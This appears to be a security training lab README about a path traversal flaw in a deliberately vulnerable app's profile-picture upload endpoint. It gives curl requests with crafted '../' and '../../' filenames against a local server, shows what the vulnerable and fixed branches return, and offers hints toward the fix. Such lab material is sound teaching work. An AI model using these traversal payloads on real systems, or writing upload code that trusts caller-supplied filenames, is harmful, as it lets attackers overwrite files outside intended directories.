# Lab 03: path traversal

## Scenario

The profile picture upload endpoint trusts the supplied upload filename.

## How to reproduce

1. Register and log in.
2. Upload a harmless PNG with a filename containing parent-directory components.
3. Check whether the file appears outside the upload directory.

```bash
pytest tests/security/test_03_path_traversal.py
```

## Testing examples

First, log in and create a tiny sample file:

```bash
TOKEN=$(curl -s -X POST http://127.0.0.1:8000/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"Shopper!Pass123"}' \
  | python -c "import sys, json; print(json.load(sys.stdin)['access_token'])")
```

```bash
printf "marker" > sample.png
```

> **Note:** On Windows PowerShell, use `curl.exe` instead of `curl`.

### Example 1: Escape `data/uploads/` with `../`

```bash
rm -f data/path-traversal-marker.txt
curl -i -X POST \
  -H "Authorization: Bearer $TOKEN" \
  -F "file=@sample.png;filename=../path-traversal-marker.txt;type=image/png" \
  http://127.0.0.1:8000/profile/picture
ls -la data/path-traversal-marker.txt
```

- **With vulnerability (`lab/03-path-traversal`):** Returns `200 OK` with `{"filename":"../path-traversal-marker.txt"}` and writes `data/path-traversal-marker.txt` outside `data/uploads/`.
- **Without vulnerability (`main`):** Ignores the caller-supplied filename, saves a server-generated `<user_id>-<uuid>.jpg` inside `data/uploads/`, and `data/path-traversal-marker.txt` does **not** exist.

### Example 2: Traverse up two levels into the project root

```bash
rm -f escape-test.txt
curl -i -X POST \
  -H "Authorization: Bearer $TOKEN" \
  -F "file=@sample.png;filename=../../escape-test.txt;type=image/png" \
  http://127.0.0.1:8000/profile/picture
ls -la escape-test.txt
```

- **With vulnerability (`lab/03-path-traversal`):** Returns `200 OK` with `{"filename":"../../escape-test.txt"}` and creates `escape-test.txt` in the project root.
- **Without vulnerability (`main`):** Writes only to `data/uploads/<user_id>-<uuid>.jpg`; `escape-test.txt` is never created.

### Automated check

```bash
pytest tests/security/test_03_path_traversal.py
```

- **With vulnerability:** Fails (`data/path-traversal-marker.txt` exists).
- **Without vulnerability:** Passes.

Clean up temporary files afterwards (`rm -f sample.png escape-test.txt data/path-traversal-marker.txt`).

## STRIDE category

Tampering.

## OWASP 2025 category

Path traversal.

## What fixed means

Uploads remain inside the configured upload directory even when caller-controlled names contain path components.

## Hints

<details>
<summary>Hint 1</summary>

The original filename is used as a filesystem path.

</details>

<details>
<summary>Hint 2</summary>

Parent-directory components change the resolved destination.

</details>

<details>
<summary>Hint 3</summary>

Use server-controlled names and verify the resolved destination stays under the upload root.

</details>
